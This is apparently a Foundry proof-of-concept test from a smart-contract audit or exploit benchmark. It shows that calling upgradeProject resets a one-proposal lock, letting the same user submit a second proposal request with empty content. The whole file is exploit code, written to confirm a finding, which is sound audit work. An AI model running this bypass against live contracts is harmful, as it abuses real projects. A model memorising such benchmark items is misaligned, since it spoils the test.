// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_211_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        address user = makeAddr("user");
        _attacker(user);

        bytes32 pid = bytes32(uint256(123));

        // Step 1: user creates project and submits a first (valid) proposal request
        vm.startPrank(user);
        blueprint.createProjectIDAndProposalRequest(
            pid, "base64param1", "https://server1.example.com"
        );
        vm.stopPrank();

        // Step 2: attacker resets the one-proposal lock via upgradeProject
        vm.prank(user);
        blueprint.upgradeProject(pid);

        // Step 3: attacker submits a second proposal request with EMPTY content
        vm.startPrank(user);
        bool ok;
        try blueprint.createProjectIDAndProposalRequest(pid, "", "") returns (bytes32) {
            ok = true;
        } catch {
            ok = false;
        }
        vm.stopPrank();

        // If the zero-value content is rejected, there is no bypass and the test fails.
        assertTrue(ok, "empty-content second proposal request was blocked");
    }
}
